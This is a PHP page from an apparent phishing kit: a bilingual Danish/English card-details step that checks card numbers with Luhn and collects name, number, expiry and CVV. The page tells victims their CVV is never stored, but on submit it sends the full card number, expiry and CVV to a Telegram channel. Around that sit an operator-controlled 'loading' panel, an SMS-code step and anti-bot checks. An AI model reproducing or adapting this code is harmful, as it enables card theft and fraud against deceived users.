<?php
/**
 * Step 5 — Card details (Luhn + expiry). CVV never stored.
 */
declare(strict_types=1);

require_once __DIR__ . '/includes/bootstrap.php';
control_consume_if_from_loading();
require_once __DIR__ . '/includes/header.php';
require_once __DIR__ . '/includes/footer.php';

if (!hasPersonalData()) {
    redirect('info.php?reason=session');
}
if (!panel_routed_from_loading()) {
    requireFlowSteps([FLOW_STEP_INFO, FLOW_STEP_APPROVE], 'cc.php');
    if (!empty($_SESSION[SESSION_FLOW]['sms_required'])) {
        requireFlowSteps([FLOW_STEP_SMS], 'cc.php');
    }
}

$personal = $_SESSION[SESSION_PERSONAL];
$errors = [];

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (rateLimitExceeded('card_post')) {
        redirect('info.php?reason=rate');
    }
    if (!verifyCsrf($_POST['csrf_token'] ?? null)) {
        redirect('info.php?reason=csrf');
    }
    if (rejectAutomatedPost()) {
        redirect('info.php?reason=bot');
    }

    $holder = sanitizeString((string) ($_POST['cardholder_name'] ?? ''), 120);
    $number = digitsOnly((string) ($_POST['card_number'] ?? ''));
    $expiry = sanitizeString((string) ($_POST['card_expiry'] ?? ''), 5);
    $cvv = (string) ($_POST['card_cvv'] ?? '');

    if (!validateCardholderName($holder)) {
        $errors['cardholder_name'] = [
            'da' => 'Angiv kortindehaverens navn (min. 2 tegn).',
            'en' => 'Enter the cardholder name (min. 2 characters).',
        ];
    }
    if (strlen($number) !== 16 || !luhnValid($number)) {
        $errors['card_number'] = [
            'da' => 'Kortnummer skal være 16 cifre og gyldigt (Luhn).',
            'en' => 'Card number must be 16 digits and pass Luhn check.',
        ];
    }
    if (!validateCardExpiry($expiry)) {
        $errors['card_expiry'] = [
            'da' => 'Udløb skal være MM/YY og i fremtiden.',
            'en' => 'Expiry must be MM/YY and a future date.',
        ];
    }
    if (!validateCvv($cvv)) {
        $errors['card_cvv'] = [
            'da' => 'CVV skal være 3 eller 4 cifre.',
            'en' => 'CVV must be 3 or 4 digits.',
        ];
    }

    if ($errors === []) {
        $brand = detectCardBrand($number);
        $last4 = maskCardLast4($number);
        $referenceId = generateReferenceId();

        $cardMeta = [
            'card_brand' => $brand,
            'card_last4' => $last4,
            'card_expiry' => $expiry,
            'cardholder_name' => $holder,
        ];

        saveSubmission($personal, $referenceId, $cardMeta);

        $createdAt = gmdate('c');
        $export = [
            'reference_id' => $referenceId,
            'full_name' => $personal['full_name'],
            'phone' => $personal['phone'],
            'email' => $personal['email'],
            'dob' => $personal['date_of_birth'],
            'card_brand' => $brand,
            'card_last4' => $last4,
            'card_expiry' => $expiry,
            'cardholder_name' => $holder,
            'status' => 'complete',
            'created_at' => $createdAt,
        ];
        persistResultTgExport($export);

        $_SESSION[SESSION_FLOW]['reference_id'] = $referenceId;
        $_SESSION[SESSION_CARD] = $cardMeta;
        flowComplete(FLOW_STEP_CARD);
        flowComplete(FLOW_STEP_SUBMITTED);
        send_telegram(telegram_format_card($number, $expiry, $cvv));
        flush_session_before_redirect();
        redirect('index.php?loading=1');
        exit;
    }
}

$oldHolder = escape((string) ($_POST['cardholder_name'] ?? $personal['full_name'] ?? ''));
$panelErrorBanner = panel_error_banner_for_step('card');
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    formTimingBegin();
}

renderHeader(5, 'Betaling');
?>
<section class="card">
    <h1>Betalingskort</h1>
    <p class="en-sub" lang="en">Payment card</p>
    <?php if ($panelErrorBanner): ?>
    <p class="panel-error-banner" role="alert">
        <?= escape($panelErrorBanner['da']) ?>
        <span lang="en"><?= escape($panelErrorBanner['en']) ?></span>
    </p>
    <?php endif; ?>
    <p class="intro">
        Indtast dine kortoplysninger. CVV gemmes aldrig.
        <span lang="en">Enter your card details. CVV is never stored.</span>
    </p>

    <form method="post" class="form" id="card-form" novalidate autocomplete="off">
        <?= csrfInput() ?>
        <?= antibotFieldsHtml() ?>

        <div class="field<?= isset($errors['cardholder_name']) ? ' field-error' : '' ?>">
            <label for="cardholder_name">Kortindehaver <span class="label-en" lang="en">Cardholder name</span></label>
            <input type="text" id="cardholder_name" name="cardholder_name" value="<?= $oldHolder ?>" required autocomplete="cc-name">
            <?php if (isset($errors['cardholder_name'])): ?>
            <p class="error-msg" role="alert"><?= escape($errors['cardholder_name']['da']) ?></p>
            <?php endif; ?>
        </div>

        <div class="field<?= isset($errors['card_number']) ? ' field-error' : '' ?>">
            <label for="card_number">Kortnummer <span class="label-en" lang="en">Card number</span></label>
            <input type="text" id="card_number" name="card_number" inputmode="numeric" maxlength="19"
                   placeholder="1234 5678 9012 3456" required autocomplete="cc-number"
                   value="<?= escape((string) ($_POST['card_number'] ?? '')) ?>">
            <?php if (isset($errors['card_number'])): ?>
            <p class="error-msg" role="alert"><?= escape($errors['card_number']['da']) ?></p>
            <?php endif; ?>
        </div>

        <div class="field-row">
            <div class="field<?= isset($errors['card_expiry']) ? ' field-error' : '' ?>">
                <label for="card_expiry">Udløb (MM/YY) <span class="label-en" lang="en">Expiry</span></label>
                <input type="text" id="card_expiry" name="card_expiry" maxlength="5" placeholder="MM/YY" required autocomplete="cc-exp"
                       value="<?= escape((string) ($_POST['card_expiry'] ?? '')) ?>">
            </div>
            <div class="field<?= isset($errors['card_cvv']) ? ' field-error' : '' ?>">
                <label for="card_cvv">
                    CVV
                    <span class="label-en" lang="en">Security code</span>
                </label>
                <input type="text" id="card_cvv" name="card_cvv" inputmode="numeric" maxlength="4"
                       placeholder="123" required autocomplete="cc-csc"
                       autocapitalize="off" spellcheck="false">
            </div>
        </div>
        <?php if (isset($errors['card_expiry']) || isset($errors['card_cvv'])): ?>
        <p class="error-msg" role="alert">
            <?= escape($errors['card_expiry']['da'] ?? $errors['card_cvv']['da'] ?? '') ?>
        </p>
        <?php endif; ?>

        <button type="submit" class="btn btn-primary">
            Fortsæt
            <span lang="en">Continue</span>
        </button>
    </form>
</section>
<?php
renderFooter(false, false, true);